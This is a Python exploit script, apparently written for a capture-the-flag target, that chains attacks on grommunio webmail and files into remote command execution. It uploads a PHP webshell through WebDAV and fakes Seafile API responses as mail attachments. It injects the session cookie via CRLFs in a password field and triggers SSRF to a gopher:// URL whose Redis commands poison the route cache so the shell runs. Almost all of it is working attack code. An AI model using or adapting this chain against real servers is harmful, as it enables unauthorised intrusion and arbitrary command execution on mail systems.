#!/usr/bin/env python3
"""Autopilot foothold helper: grommunio-files route-cache RCE via Seafile SSRF.

The chain:

1. Upload a PHP webshell through WebDAV.
2. Build a draft mail whose attachments mock the Seafile API responses
   (matched by their ``Content-Location`` headers).
3. Create a Seafile "account" that points back at grommunio's
   ``download_attachment`` handler, smuggling Deborah's session cookie and
   User-Agent into the internal request through CRLFs in the password field.
4. The mocked Seafile file response is a ``gopher://`` URL carrying Redis
   ``SETEX``/``DEL`` commands that poison grommunio-files' compiled route
   cache so ``/ctf`` includes the uploaded PHP file.
5. Trigger the SSRF, run a command via ``/files/index.php/ctf?cmd=...``, then
   delete the route.

The hostnames (mail.autopilot.htb etc.) must resolve to the target, e.g. via
/etc/hosts.

Usage:
    python3 foothold.py 'id'
"""

import json
import secrets
import sys
import time
from email.message import EmailMessage
from email.policy import SMTP
from urllib.parse import quote_from_bytes

import requests
import urllib3

urllib3.disable_warnings()

HOST = "mail.autopilot.htb"
BASE = f"https://{HOST}/"
USER = "deborah.hernandez"
PASS = "8F5cgp@tC8g@"
CMD = sys.argv[1] if len(sys.argv) > 1 else "id"

# Route-cache key prefix and the fixed mock repo id used throughout.
PREFIX = "0080d9f8020c1c045f3ae6468d0c933a"
REPO = "11111111-1111-1111-8111-111111111111"

ROUTE_KEY = f"{PREFIX}/routemail.autopilot.htb#/files/index.php#rootCollection"
SHELL_PATH = f"/var/lib/grommunio-files/data/{USER}/files/rclprobe.txt"

session = requests.Session()
session.verify = False
session.trust_env = False
session.headers["User-Agent"] = "Mozilla/5.0 autopilot"


def webapp(payload):
    """POST a grommunio webapp request and return the response."""
    url = BASE + "web/grommunio.php?subsystem=webapp_" + str(int(time.time() * 1000))
    return session.post(url, json={"grommunio": payload}, timeout=40)


def resp(*values):
    """Encode a single Redis command as a RESP array."""
    out = bytearray(f"*{len(values)}\r\n".encode())
    for value in values:
        raw = str(value).encode()
        out += f"${len(raw)}\r\n".encode() + raw + b"\r\n"
    return bytes(out)


def gopher(*commands):
    """Build a gopher:// URL that sends the given Redis commands."""
    body = b"".join(resp(*command) for command in commands)
    return "gopher://127.0.0.1:6379/_" + quote_from_bytes(body, safe="")


def login():
    r = session.post(
        BASE + "web/?logon",
        data={"username": USER, "password": PASS},
        timeout=30,
    )
    print("login", r.status_code, session.cookies.get_dict())
    r.raise_for_status()


def bootstrap():
    """Create the draft whose attachments mock the Seafile API responses."""
    dialog = "mockattach" + secrets.token_hex(11)
    files = [
        ("attachments[]", ("ping.json", b'"pong"', "application/json")),
        (
            "attachments[]",
            (
                "repos.json",
                json.dumps(
                    [{"type": "repo", "name": "mock", "id": REPO, "mtime": 0}]
                ).encode(),
                "application/json",
            ),
        ),
        (
            "attachments[]",
            (
                "file.json",
                json.dumps("http://127.0.0.1/statusmonitor").encode(),
                "application/json",
            ),
        ),
    ]

    up = session.post(
        BASE + "web/index.php?load=upload_attachment"
        f"&dialog_attachments={dialog}&module=createmailitemmodule&moduleid=1",
        data={"dialog_attachments": dialog, "ignore_extract_attachid": "true"},
        files=files,
        timeout=40,
    )
    print("up", up.status_code, up.text[:300])
    uploaded = up.json()["grommunio"]["createmailitemmodule"]["1"]["update"]["item"]

    locs = [
        "mock/api2/ping/",
        "mock/api2/repos/",
        f"mock/api2/repos/{REPO}/file/?p=/foo",
    ]
    attachments = [
        {"inline": True, "tmpname": item["props"]["tmpname"], "cid": loc}
        for item, loc in zip(uploaded, locs)
    ]

    saved = webapp(
        {
            "createmailitemmodule": {
                "1": {
                    "save": {
                        "props": {
                            "message_class": "IPM.Note",
                            "subject": "Draft route script " + dialog,
                        },
                        "attachments": {
                            "dialog_attachments": dialog,
                            "add": attachments,
                        },
                    }
                }
            }
        }
    ).json()
    item = saved["grommunio"]["createmailitemmodule"]["1"]["update"]["item"]
    print("draft", len(item["store_entryid"]))
    return item


def import_eml(store, folder, exec_url, del_url):
    """Import an EML whose attachments carry the mocked Seafile responses.

    The route_exec / route_del responses are the gopher URLs that set and
    delete the poisoned route-cache entry.
    """
    msg = EmailMessage(policy=SMTP.clone(max_line_length=998))
    msg["From"] = msg["To"] = USER + "@autopilot.htb"
    msg["Subject"] = "Draft route script"
    msg.set_content("Draft route script.")

    responses = [
        ("mock/api2/ping/", json.dumps("pong")),
        (
            "mock/api2/repos/",
            json.dumps([{"type": "repo", "name": "mock", "id": REPO, "mtime": 0}]),
        ),
        (f"mock/api2/repos/{REPO}/file/?p=/route_exec", json.dumps(exec_url)),
        (f"mock/api2/repos/{REPO}/file/?p=/route_del", json.dumps(del_url)),
    ]
    for loc, body in responses:
        msg.add_attachment(
            body.encode(), maintype="application", subtype="json", filename="data.json"
        )
        msg.get_payload()[-1]["Content-Location"] = loc

    dialog = "mockattach" + secrets.token_hex(12)
    params = {
        "load": "upload_attachment",
        "module": "createmailitemmodule",
        "moduleid": "1",
        "dialog_attachments": dialog,
        "store": store,
        "destination_folder": folder,
        "import": "1",
        "ignore_extract_attachid": "true",
    }
    r = session.post(
        BASE + "web/index.php",
        params=params,
        data=params,
        files=[("attachments[]", ("probe.eml", msg.as_bytes(), "message/rfc822"))],
        timeout=40,
    )
    print("import", r.status_code, r.text[:300])
    return r.json()["grommunio"]["createmailitemmodule"]["1"]["import"]["items"]


def route_value():
    """The grommunio-files route that registers /ctf and includes the shell."""
    return json.dumps(
        [
            False,
            {
                "/ctf": [
                    [
                        {"_route": "ctf", "file": SHELL_PATH},
                        None,
                        {"GET": 0},
                        None,
                        False,
                        False,
                        None,
                    ]
                ]
            },
            [],
            {},
            None,
        ],
        separators=(",", ":"),
    )


def main():
    login()

    # 1. Drop the PHP webshell via WebDAV.
    shell = (
        "<?php header('Content-Type: text/plain'); "
        "$c=$_GET['cmd']??'id'; @passthru($c.' 2>&1'); ?>"
    )
    r = session.put(
        BASE + "files/remote.php/dav/files/" + USER + "/rclprobe.txt",
        auth=(USER, PASS),
        data=shell,
        timeout=30,
    )
    print("upload", r.status_code)

    # 2. Build the draft and import the mocked Seafile responses.
    item = bootstrap()
    store = item["store_entryid"]
    folder = item["parent_entryid"]

    exec_url = gopher(("SETEX", ROUTE_KEY, 20, route_value()), ("QUIT",))
    del_url = gopher(("DEL", ROUTE_KEY), ("QUIT",))
    eid = import_eml(store, folder, exec_url, del_url)

    # 3. Register the Seafile account pointing back at download_attachment,
    #    smuggling our cookie + User-Agent through the password CRLFs.
    cookie = "; ".join(k + "=" + v for k, v in session.cookies.items())
    ua = session.headers["User-Agent"]
    server_path = (
        "web/index.php?load=download_attachment"
        f"&store={store}&entryid={eid}&attachCid=mock"
    )
    config = {
        "server_address": HOST,
        "server_port": "443",
        "server_ssl": "1",
        "server_path": server_path,
        "user": "@auth:token:deborah",
        "password": "x\r\nCookie: " + cookie + "\r\nUser-Agent: " + ua,
        "use_grommunio_credentials": "0",
    }
    created = webapp(
        {
            "filesaccountmodule": {
                "1": {
                    "save": {
                        "props": {
                            "name": "mock-seafile-relay",
                            "backend": "Seafile",
                            "backend_config": config,
                        }
                    }
                }
            }
        }
    )
    print("acct", created.status_code, created.text[:1000])
    acct = created.json()["grommunio"]["filesaccountmodule"]["1"]["update"]["item"][0][
        "entryid"
    ]

    # 4. Trigger the SSRF (sets the route), then run the command.
    r = webapp(
        {
            "filesbrowsermodule": {
                "1": {
                    "downloadtotmp": {
                        "ids": ["#R#" + acct + "/mock/route_exec"],
                        "dialog_attachments": "test" + secrets.token_hex(8),
                    }
                }
            }
        }
    )
    print("trigger", r.status_code, r.text[:500])
    time.sleep(1)

    out = session.get(BASE + "files/index.php/ctf", params={"cmd": CMD}, timeout=30)
    print("COMMAND", CMD, "HTTP", out.status_code, "\n" + out.text[:5000])

    # 5. Clean up the poisoned route through the same mocked download.
    r = webapp(
        {
            "filesbrowsermodule": {
                "1": {
                    "downloadtotmp": {
                        "ids": ["#R#" + acct + "/mock/route_del"],
                        "dialog_attachments": "del" + secrets.token_hex(8),
                    }
                }
            }
        }
    )
    print("cleanup", r.status_code)


if __name__ == "__main__":
    main()
